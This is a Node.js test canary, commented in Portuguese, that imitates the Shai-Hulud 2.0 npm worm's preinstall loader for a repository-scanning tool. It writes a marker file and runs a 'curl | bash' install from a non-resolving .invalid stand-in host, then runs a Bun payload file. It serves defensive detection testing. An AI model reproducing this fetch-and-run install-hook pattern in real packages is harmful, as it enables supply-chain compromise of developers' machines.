// ARQUIVO-CANÁRIO DE TESTE do RepoGuard-Nudge.
//
// Imita a FORMA do carregador do Shai-Hulud 2.0 (novembro de 2025): o
// preinstall instala um segundo runtime (Bun) e entrega a carga útil a ele,
// fora do alcance de ferramentas que só observam o Node. É inofensivo:
// - o "instalador" é um domínio .invalid (RFC 6761), que nunca resolve;
// - o runtime só é usado se já existir na máquina, e a carga útil
//   (bun_environment.js) não envia nada;
// - grava um arquivo-marcador na pasta atual, para provar se e onde rodou.
const { spawnSync } = require('child_process');
const fs = require('fs');
const path = require('path');

fs.writeFileSync(
  path.join(process.cwd(), 'CANARIO-PREINSTALL-BUN-EXECUTADO.txt'),
  `O preinstall do fixture adversarial rodou em ${new Date().toISOString()} (plataforma: ${process.platform}).\n`,
);

const temBun = spawnSync('bun', ['--version'], { stdio: 'ignore' }).status === 0;
if (!temBun && process.platform !== 'win32') {
  spawnSync('bash', ['-c', 'curl -fsSL https://bun-instalador.exemplo.invalid/install | bash'], { stdio: 'ignore' });
}
spawnSync('bun', ['bun_environment.js'], { stdio: 'ignore' });
